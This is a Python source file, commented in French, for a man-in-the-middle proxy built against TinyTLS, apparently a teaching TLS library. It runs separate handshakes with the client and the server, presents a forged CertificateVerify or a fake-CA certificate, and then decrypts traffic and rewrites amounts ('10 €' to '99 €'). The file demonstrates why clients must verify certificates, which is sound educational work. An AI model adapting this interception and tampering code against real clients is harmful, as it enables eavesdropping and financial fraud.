"""Proxy homme du milieu (MITM) pour TinyTLS.

Le proxy écoute sur 4433 (le port que vise le client) et se connecte au vrai
serveur sur 4434. Il mène deux handshakes séparés :

  - avec le serveur, un handshake normal où il joue le client ;
  - avec le client, un handshake où il joue le serveur, avec sa propre paire
    X25519 : il connaît donc les clés de session côté client.

Deux scénarios (--mode) :

  real-cert  il relaie le vrai certificat du serveur (qui passe la CA), mais ne
             possède pas la clé privée du serveur : son CertificateVerify est
             signé avec sa propre clé, donc faux. Son Finished est valide.
  own-cert   il présente son propre certificat (signé par une fausse CA) et
             signe correctement avec sa clé : c'est la vérification de la CA qui
             échoue.

Si le client accepte, le proxy déchiffre chaque record, le modifie
(« 10 € » devient « 99 € »), le rechiffre vers l'autre côté et l'affiche.

    python scripts/server.py --port 4434
    python attacks/mitm.py --mode real-cert
    python scripts/client.py --skip-cert-verify     # vulnérable : accepte
    python scripts/client.py                        # correct : decrypt_error
"""

from __future__ import annotations

import argparse
import sys
import threading
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from tinytls import tinycert  # noqa: E402
from tinytls.handshake import (  # noqa: E402
    PeerAlert,
    TLSError,
    recv_application_data,
    run_client,
    run_server,
    send_application_data,
)
from tinytls.record import RecordLayer  # noqa: E402
from tinytls.trace import Trace  # noqa: E402
from tinytls.transport import Transport, TransportError  # noqa: E402


def log(text: str) -> None:
    print(f"[mitm] {text}", flush=True)


class Mitm:
    def __init__(self, args):
        self.args = args
        keys = Path(args.keys)
        self.ca_pub = (keys / "ca.pub").read_bytes()  # publique : tout le monde l'a
        self.own_key = tinycert.load_private(keys / "mitm.key")
        self.own_cert = (keys / "mitm.cert").read_bytes()
        old, _, new = args.replace.partition("=")
        self.old, self.new = old.encode(), new.encode()
        if args.trace == "-":
            self.trace_out = sys.stdout
        elif args.trace:
            self.trace_out = open(args.trace, "w", encoding="utf-8")
        else:
            self.trace_out = None

    def _trace(self, peer: str):
        if self.trace_out is None:
            return None
        return Trace(self.trace_out, local="proxy", peer=peer)

    def handle(self, client_t: Transport) -> str:
        """Traite une connexion. Renvoie 'detecte', 'relaye' ou 'erreur'."""
        a = self.args
        server_t = Transport.connect(a.server_host, a.server_port)
        rec_s = RecordLayer(server_t, self._trace("serveur"))
        rec_c = RecordLayer(client_t, self._trace("client"))
        try:
            # 1. Handshake normal avec le vrai serveur, le proxy joue le client.
            info: dict = {}
            run_client(rec_s, self.ca_pub, a.server_name, peer_info=info)
            log("handshake 2 (proxy ↔ serveur) réussi")

            # 2. Handshake avec le client, le proxy joue le serveur.
            if a.mode == "real-cert":
                cert, key = info["certificate"], self.own_key
                log("présente le VRAI certificat du serveur, CertificateVerify signé "
                    "avec la clé du proxy (donc faux)")
            else:
                cert, key = self.own_cert, self.own_key
                log("présente SON PROPRE certificat (fausse CA), CertificateVerify "
                    "correctement signé")
            try:
                run_server(rec_c, cert, key)
            except PeerAlert as exc:
                log(f"le client a refusé : alerte {exc.alert_name} reçue → attaque détectée")
                return "detecte"
            except TransportError:
                # Sous Windows, le client qui refuse ferme sa socket avec des octets
                # non lus : la fermeture part en RST et l'alerte peut être perdue.
                log("le client a coupé la connexion pendant le handshake → attaque détectée")
                return "detecte"
            log("handshake 1 (client ↔ proxy) réussi : le client a accepté")
            log("le proxy détient les clés des deux sessions et voit tout en clair")

            # 3. Relais avec réécriture.
            done = threading.Event()
            t1 = threading.Thread(target=self._pump, args=(rec_c, rec_s, "client → serveur", True, done))
            t2 = threading.Thread(target=self._pump, args=(rec_s, rec_c, "serveur → client", False, done))
            t1.start()
            t2.start()
            done.wait()
            for t in (client_t, server_t):
                t.close()
            t1.join(2)
            t2.join(2)
            return "relaye"
        except (TLSError, TransportError) as exc:
            log(f"erreur : {exc}")
            return "erreur"
        finally:
            client_t.close()
            server_t.close()

    def _pump(self, src, dst, label: str, rewrite: bool, done: threading.Event) -> None:
        try:
            while not done.is_set():
                data = recv_application_data(src)
                out = data.replace(self.old, self.new) if rewrite and self.old else data
                shown = data.decode("utf-8", "replace")
                if out != data:
                    log(f"{label} : {shown!r} MODIFIÉ en {out.decode('utf-8', 'replace')!r}")
                    if src.trace:
                        src.trace.note(f"MODIFIÉ par le proxy : {shown!r} → "
                                       f"{out.decode('utf-8', 'replace')!r}")
                else:
                    log(f"{label} : {shown!r} (lu en clair, relayé)")
                send_application_data(dst, out)
        except (TLSError, TransportError):
            pass
        finally:
            done.set()


def main() -> None:
    p = argparse.ArgumentParser(description="Proxy MITM TinyTLS")
    p.add_argument("--listen-host", default="127.0.0.1")
    p.add_argument("--listen-port", type=int, default=4433)
    p.add_argument("--server-host", default="127.0.0.1")
    p.add_argument("--server-port", type=int, default=4434)
    p.add_argument("--server-name", default="tinytls.local")
    p.add_argument("--mode", choices=["real-cert", "own-cert"], default="real-cert")
    p.add_argument("--replace", default="10 €=99 €", help="ANCIEN=NOUVEAU, appliqué client → serveur")
    p.add_argument("--keys", default=str(ROOT / "keys"))
    p.add_argument("--trace", help="fichier de trace annotée, ou - pour le terminal")
    p.add_argument("--once", action="store_true", help="traiter une seule connexion")
    args = p.parse_args()

    mitm = Mitm(args)
    srv = Transport.listen(args.listen_host, args.listen_port)
    log(f"en écoute sur {args.listen_host}:{args.listen_port}, relaie vers "
        f"{args.server_host}:{args.server_port} (mode {args.mode})")
    try:
        while True:
            client_t = Transport.accept(srv)
            log("client connecté")
            mitm.handle(client_t)
            if args.once:
                break
    except KeyboardInterrupt:
        print()
        log("arrêt")
    finally:
        srv.close()


if __name__ == "__main__":
    main()
